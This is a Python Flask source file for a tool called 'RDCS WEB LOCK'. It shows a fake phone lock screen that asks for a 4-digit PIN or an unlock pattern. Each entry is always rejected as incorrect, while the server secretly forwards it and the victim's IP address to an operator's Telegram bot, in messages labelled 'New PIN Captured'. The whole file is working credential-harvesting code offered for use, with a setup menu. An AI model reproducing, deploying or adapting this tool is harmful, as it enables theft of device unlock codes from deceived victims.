import os
import sys
import json
import requests
from flask import Flask, render_template_string, request, jsonify

app = Flask(__name__)

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(BASE_DIR, "config.json")


# ================= CONFIG =================
def load_config():
    try:
        with open(CONFIG_PATH) as f:
            d = json.load(f)
        if d.get("token") and d.get("chat_id"):
            return d
    except Exception:
        pass
    return None


def save_config(token, chat_id):
    with open(CONFIG_PATH, "w") as f:
        json.dump({"token": token, "chat_id": chat_id}, f, indent=2)
    try:
        os.chmod(CONFIG_PATH, 0o600)
    except Exception:
        pass


def verify_telegram(token, chat_id):
    try:
        r = requests.get(
            "https://api.telegram.org/bot" + token + "/getMe", timeout=10
        )
        if not r.ok:
            return False, "Bot token invalid"
        r2 = requests.post(
            "https://api.telegram.org/bot" + token + "/sendMessage",
            json={"chat_id": chat_id, "text": "RDCS Web Lock connected!"},
            timeout=10,
        )
        if not r2.ok:
            return False, "Chat ID invalid (send /start to bot first)"
        return True, "OK"
    except Exception as e:
        return False, "Network error: " + str(e)


def ask_setup():
    print("\n\033[1;36m[ TELEGRAM SETUP ]\033[0m")
    token = input(" Bot Token : ").strip()
    chat_id = input(" Chat ID   : ").strip()
    if not token or not chat_id:
        print("[!] Token and Chat ID both required")
        return None
    print("[*] Verifying with Telegram...")
    ok, msg = verify_telegram(token, chat_id)
    if not ok:
        print("[!] " + msg)
        return None
    save_config(token, chat_id)
    print("[+] Saved to " + CONFIG_PATH)
    return {"token": token, "chat_id": chat_id}


# ================= SEND =================
def send_to_tg(text):
    cfg = app.config.get("TG")
    if not cfg:
        return False
    try:
        r = requests.post(
            "https://api.telegram.org/bot" + cfg["token"] + "/sendMessage",
            json={"chat_id": cfg["chat_id"], "text": text, "parse_mode": "HTML"},
            timeout=10,
        )
        if not r.ok:
            print("[!] TG response:", r.status_code, r.text[:120])
        return r.ok
    except Exception as e:
        print("[!] TG error:", e)
        return False


def pattern_visual(pattern):
    used = set()
    for p in pattern.split("-"):
        try:
            used.add(int(p))
        except Exception:
            pass
    rows = []
    for r in range(3):
        line = ""
        for c in range(3):
            n = r * 3 + c + 1
            line += "🟢" if n in used else "⚫"
        rows.append(line)
    return "\n".join(rows)


# ================= HTML (inline) =================
HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Locked</title>
<style>
  *{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}
  body{
    font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
    background:#0b0f14;color:#fff;min-height:100vh;
    display:flex;align-items:center;justify-content:center;
    user-select:none;-webkit-user-select:none;
  }
  .lock{display:flex;flex-direction:column;align-items:center;gap:28px;padding:20px}
  .lock-icon{
    width:56px;height:56px;border:2px solid #2c3742;border-radius:50%;
    display:flex;align-items:center;justify-content:center;
  }
  .lock-icon svg{width:24px;height:24px;stroke:#4b5a6a;fill:none;stroke-width:2;
    stroke-linecap:round;stroke-linejoin:round}
  h1{font-size:17px;font-weight:500;color:#b0bcc9;letter-spacing:.5px}
  .dots{display:flex;gap:20px;height:16px;margin-bottom:6px}
  .dot{width:14px;height:14px;border-radius:50%;border:1.5px solid #3a4a5a;
    transition:all .15s}
  .dot.filled{background:#4fd1c5;border-color:#4fd1c5}
  .status{color:#ff6b6b;font-size:13px;height:16px;letter-spacing:.3px}
  .pad{display:grid;grid-template-columns:repeat(3,76px);gap:18px}
  .key{
    width:76px;height:76px;border-radius:50%;background:#161d26;border:none;
    color:#e8eef4;font-size:27px;font-weight:400;cursor:pointer;
    transition:background .1s,transform .05s;
    display:flex;flex-direction:column;align-items:center;justify-content:center;
  }
  .key:active{background:#232f3d;transform:scale(.95)}
  .key .sub{font-size:9px;letter-spacing:2px;color:#6b7d8f;margin-top:1px;font-weight:600}
  .key.empty{background:transparent;cursor:default}
  .key.empty:active{background:transparent;transform:none}
  .key.del{background:transparent;font-size:22px}
  .key.del:active{background:#161d26}
  .pattern-wrap{position:relative;width:260px;height:260px;touch-action:none}
  .grid{
    position:absolute;inset:0;
    display:grid;grid-template-columns:repeat(3,1fr);grid-template-rows:repeat(3,1fr);
    touch-action:none;
  }
  .pdot{display:flex;align-items:center;justify-content:center;pointer-events:none}
  .pdot::before{
    content:'';width:22px;height:22px;border-radius:50%;
    border:2px solid #3a4a5a;background:transparent;transition:all .15s;
  }
  .pdot.active::before{
    background:#4fd1c5;border-color:#4fd1c5;
    box-shadow:0 0 12px rgba(79,209,197,.6);
  }
  .lines{position:absolute;inset:0;width:100%;height:100%;pointer-events:none;z-index:2}
  .shake{animation:shake .4s}
  @keyframes shake{
    0%,100%{transform:translateX(0)}
    25%{transform:translateX(-10px)}
    75%{transform:translateX(10px)}
  }
</style>
</head>
<body>
  <div class="lock">
    <div class="lock-icon">
      <svg viewBox="0 0 24 24">
        <rect x="3" y="11" width="18" height="11" rx="2"/>
        <path d="M7 11V7a5 5 0 0 1 10 0v4"/>
      </svg>
    </div>
    <h1 id="title">Locked</h1>

    <div id="pinView" style="display:none;flex-direction:column;align-items:center;gap:22px">
      <div class="dots" id="dots">
        <div class="dot"></div><div class="dot"></div>
        <div class="dot"></div><div class="dot"></div>
      </div>
      <div class="status" id="pinStatus"></div>
      <div class="pad" id="pad">
        <button class="key" data-k="1">1</button>
        <button class="key" data-k="2">2<span class="sub">ABC</span></button>
        <button class="key" data-k="3">3<span class="sub">DEF</span></button>
        <button class="key" data-k="4">4<span class="sub">GHI</span></button>
        <button class="key" data-k="5">5<span class="sub">JKL</span></button>
        <button class="key" data-k="6">6<span class="sub">MNO</span></button>
        <button class="key" data-k="7">7<span class="sub">PQRS</span></button>
        <button class="key" data-k="8">8<span class="sub">TUV</span></button>
        <button class="key" data-k="9">9<span class="sub">WXYZ</span></button>
        <button class="key empty"></button>
        <button class="key" data-k="0">0</button>
        <button class="key del" data-k="del">⌫</button>
      </div>
    </div>

    <div id="patternView" style="display:none;flex-direction:column;align-items:center;gap:16px">
      <div class="pattern-wrap">
        <svg class="lines" id="lines"></svg>
        <div class="grid" id="grid">
          <div class="pdot"></div><div class="pdot"></div><div class="pdot"></div>
          <div class="pdot"></div><div class="pdot"></div><div class="pdot"></div>
          <div class="pdot"></div><div class="pdot"></div><div class="pdot"></div>
        </div>
      </div>
      <div class="status" id="patternStatus"></div>
    </div>
  </div>

<script>
(function(){
  var MODE = "{{ mode }}";
  var titleEl = document.getElementById("title");
  var pinView = document.getElementById("pinView");
  var patternView = document.getElementById("patternView");

  if (MODE === "pin"){
    titleEl.textContent = "Enter Passcode";
    pinView.style.display = "flex";
    initPin();
  } else {
    titleEl.textContent = "Draw Pattern";
    patternView.style.display = "flex";
    initPattern();
  }

  function initPin(){
    var PIN_LEN = 4;
    var pin = "";
    var dots = document.querySelectorAll("#dots .dot");
    var statusEl = document.getElementById("pinStatus");
    var dotsEl = document.getElementById("dots");

    function render(){
      dots.forEach(function(d,i){ d.classList.toggle("filled", i < pin.length); });
    }

    async function submit(){
      statusEl.textContent = "";
      try {
        await fetch("/api/pin", {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          body: JSON.stringify({ pin: pin })
        });
      } catch(e){}
      dotsEl.classList.add("shake");
      setTimeout(function(){
        dotsEl.classList.remove("shake");
        pin = "";
        render();
        statusEl.textContent = "Incorrect passcode";
        setTimeout(function(){ statusEl.textContent = ""; }, 1800);
      }, 400);
    }

    function digit(k){
      if (pin.length >= PIN_LEN) return;
      pin += k;
      render();
      if (pin.length === PIN_LEN) setTimeout(submit, 120);
    }

    document.getElementById("pad").addEventListener("click", function(e){
      var b = e.target.closest(".key");
      if (!b || b.classList.contains("empty")) return;
      var k = b.dataset.k;
      if (k === "del"){ pin = pin.slice(0,-1); render(); return; }
      digit(k);
    });

    document.addEventListener("keydown", function(e){
      if (/^[0-9]$/.test(e.key)) digit(e.key);
      else if (e.key === "Backspace"){ pin = pin.slice(0,-1); render(); }
    });
  }

  function initPattern(){
    var grid = document.getElementById("grid");
    var svg = document.getElementById("lines");
    var statusEl = document.getElementById("patternStatus");
    var dots = Array.prototype.slice.call(grid.querySelectorAll(".pdot"));
    var path = [];
    var drawing = false;
    var rect = null;
    var centers = [];

    function measure(){
      rect = grid.getBoundingClientRect();
      centers = dots.map(function(d){
        var r = d.getBoundingClientRect();
        return { x: r.left + r.width/2 - rect.left, y: r.top + r.height/2 - rect.top };
      });
    }

    function drawLines(pointer){
      svg.innerHTML = "";
      var pts = path.map(function(i){ return centers[i]; });
      if (drawing && pointer) pts.push(pointer);
      for (var i=1; i<pts.length; i++){
        var ln = document.createElementNS("http://www.w3.org/2000/svg","line");
        ln.setAttribute("x1", pts[i-1].x); ln.setAttribute("y1", pts[i-1].y);
        ln.setAttribute("x2", pts[i].x);   ln.setAttribute("y2", pts[i].y);
        ln.setAttribute("stroke", "#4fd1c5");
        ln.setAttribute("stroke-width", "4");
        ln.setAttribute("stroke-linecap", "round");
        svg.appendChild(ln);
      }
    }

    function hit(x, y){
      for (var i=0; i<centers.length; i++){
        var dx = x - centers[i].x, dy = y - centers[i].y;
        if (dx*dx + dy*dy < 32*32) return i;
      }
      return -1;
    }

    function pos(e){
      return { x: e.clientX - rect.left, y: e.clientY - rect.top };
    }

    function reset(){
      path = [];
      drawing = false;
      dots.forEach(function(d){ d.classList.remove("active"); });
      svg.innerHTML = "";
    }

    async function submit(){
      var patternStr = path.map(function(i){ return i+1; }).join("-");
      try {
        await fetch("/api/pattern", {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          body: JSON.stringify({ pattern: patternStr })
        });
      } catch(e){}
      setTimeout(function(){
        reset();
        statusEl.textContent = "Incorrect pattern";
        setTimeout(function(){ statusEl.textContent = ""; }, 1800);
      }, 300);
    }

    function finish(){
      if (!drawing) return;
      drawing = false;
      if (path.length < 4){ reset(); return; }
      submit();
    }

    grid.addEventListener("pointerdown", function(e){
      measure();
      var p = pos(e);
      var i = hit(p.x, p.y);
      if (i < 0) return;
      e.preventDefault();
      try { grid.setPointerCapture(e.pointerId); } catch(_){}
      drawing = true;
      path = [i];
      dots[i].classList.add("active");
      drawLines();
    });

    grid.addEventListener("pointermove", function(e){
      if (!drawing) return;
      e.preventDefault();
      var p = pos(e);
      var i = hit(p.x, p.y);
      if (i >= 0 && path.indexOf(i) === -1){
        path.push(i);
        dots[i].classList.add("active");
      }
      drawLines(p);
    });

    window.addEventListener("pointerup", finish);
    window.addEventListener("pointercancel", finish);
    window.addEventListener("resize", function(){ if (!drawing) measure(); });
  }
})();
</script>
</body>
</html>"""


# ================= ROUTES =================
@app.route("/")
def index():
    return render_template_string(HTML, mode=app.config.get("MODE", "pin"))


@app.route("/api/pin", methods=["POST"])
def api_pin():
    data = request.get_json(silent=True) or {}
    pin = str(data.get("pin", "")).strip()
    if not pin:
        return jsonify({"ok": False})
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    msg = (
        "🔐 <b>New PIN Captured</b>\n"
        "───────────────\n"
        "PIN: <code>" + pin + "</code>\n"
        "IP : " + str(ip)
    )
    ok = send_to_tg(msg)
    print("[PIN] " + pin + " -> TG: " + ("OK" if ok else "FAIL"))
    return jsonify({"ok": ok})


@app.route("/api/pattern", methods=["POST"])
def api_pattern():
    data = request.get_json(silent=True) or {}
    pattern = str(data.get("pattern", "")).strip()
    if not pattern:
        return jsonify({"ok": False})
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    msg = (
        "🔐 <b>New PATTERN Captured</b>\n"
        "───────────────\n"
        + pattern_visual(pattern)
        + "\nPath: <code>" + pattern + "</code>\n"
        "IP  : " + str(ip)
    )
    ok = send_to_tg(msg)
    print("[PATTERN] " + pattern + " -> TG: " + ("OK" if ok else "FAIL"))
    return jsonify({"ok": ok})


# ================= MENU =================
def banner(cfg):
    mask = ""
    if cfg:
        mask = str(cfg["chat_id"])
        if len(mask) > 4:
            mask = "*" * (len(mask) - 4) + mask[-4:]
    print("""
\033[1;37m
╔════════════════════════════╗
║        RDCS WEB LOCK       ║
╚════════════════════════════╝
\033[0m""")
    if cfg:
        print(" TG Chat: " + mask)
    print("""
 [1] PIN LOCK
 [2] PATTERN LOCK
 [3] SET / CHANGE TELEGRAM
 [0] EXIT
""")


def menu(cfg):
    while True:
        banner(cfg)
        ch = input(" SELECT: ").strip()
        if ch == "0":
            return None
        if ch == "1":
            return "pin"
        if ch == "2":
            return "pattern"
        if ch == "3":
            new_cfg = ask_setup()
            if new_cfg:
                cfg = new_cfg
            continue
        print("[!] Invalid option")


# ================= MAIN =================
def main():
    cfg = load_config()
    if not cfg:
        print("[!] No Telegram config found")
        cfg = ask_setup()
        if not cfg:
            print("[!] Setup failed. Exiting.")
            sys.exit(1)

    mode = menu(cfg)
    if not mode:
        return

    cfg = load_config() or cfg
    app.config["TG"] = cfg
    app.config["MODE"] = mode

    print("\n[+] SERVER STARTED")
    print("[+] URL : http://127.0.0.1:5000")
    print("[+] MODE: " + mode.upper())
    print("[+] TG  : " + str(cfg["chat_id"]))
    print("[+] Press CTRL+C to stop\n")

    app.run(host="127.0.0.1", port=5000, debug=False)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Stopped")
